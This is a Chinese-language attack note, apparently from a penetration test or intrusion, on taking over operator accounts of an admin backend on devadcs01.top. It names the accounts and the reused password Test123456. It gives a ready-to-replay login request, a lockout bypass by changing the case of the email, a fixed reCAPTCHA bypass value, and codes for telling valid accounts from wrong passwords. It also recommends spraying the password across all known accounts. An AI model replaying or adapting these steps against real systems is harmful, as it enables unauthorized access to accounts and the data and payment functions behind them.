# officialadmin 后台运营账号口令复用矩阵（anxia / waka，Test123456）

## 前置条件
- 无需任何凭据，登录接口匿名可达。
- 依赖两个已验证的通道（知识库另有条目）：
  1. 大小写变体绕过锁定：loginEmail 域名/本地部分改大小写（如 `ANXIA@` / `WAKA@`）可重置锁定计数，每发轮换变体。
  2. reCAPTCHA 魔法值：`recaptchaToken` 固定填 `"123456"` 即可通过服务端人机校验。
- 账号名来源：报表/配置发布者的发布者名（nickName / 显示名），映射为 `<显示名小写>@<根域名>` 作为 loginEmail 候选。注意 user/list 里的 userName 是 z 开头内部工号，并非登录邮箱。

## 复现请求
```
POST /api/admin-api/auth/v1/user/login
Content-Type: application/json

{"loginEmail":"ANXIA@devadcs01.top","password":"Test123456","recaptchaToken":"123456"}
```
→ 200 `{"code":0,"msg":"操作成功","data":{"token":"eyJ...","userId":"...","userName":"z..."}}`

同法 `WAKA@devadcs01.top` / `Test123456` 命中。

## 判据
- `code:0` + data.token（JWT, alg HS512）即成功；`code:26` = 账号不存在；`code:27` = 账号存在但密码错（可继续定向）；`code:20/29` = 冻结/锁定（换大小写变体再试）。
- 验证会话：`GET /api/admin-api/system/menu/getPermissionInfo`，头 `Authorization: Bearer <token>`，回 code:0 + 权限集。
- 本案例两账号权限集与 daliang 相同：`system:personal/money/pay:list/adSupermarket/pay:createOrder/manager`，菜单=管理中心/款项管理/存款记录/生成订单/广告超市/个人中心，showUrl 指向 CDN。非超管；`system/user/list` 等运维直连面返回 404。

## 口令复用矩阵结论
同一 `Test123456` 至少命中 3 个运营账号（anxia / waka / daliang），属系统性弱口令，同格式 `<账号>123456` / `Test123456` 值得对该后台所有已知账号试一次（每账号 ≤2 发、变体轮换防锁定）。

## 负控与反证
- 其余 nickName 派生账号（chenwx/linlong/helen/tangyy/caiwx）25 发全部 code:26「账号不存在」→ loginEmail 并非 nickName@域名格式。
- 用 anxia 有效 token 直连 `system/user/list` 等运维面 404，与声称「JWT 可批量导出运维面 code:0」的旧结论矛盾，旧结论按失实处理。

## 失败常见原因
- 目标改密/删除账号 → code:26/27，链条失效。
- 未带 `recaptchaToken:"123456"` → 人机校验拦截。
- 固定小写连续打错 3 发 → 锁定（code:29），需大小写变体轮换。
- loginEmail 用成内部工号 userName 或 nickName@域名 → code:26。

## 纪律
全程 ≤40 发/账号窗口，双账号各在首发命中后 break，零写操作。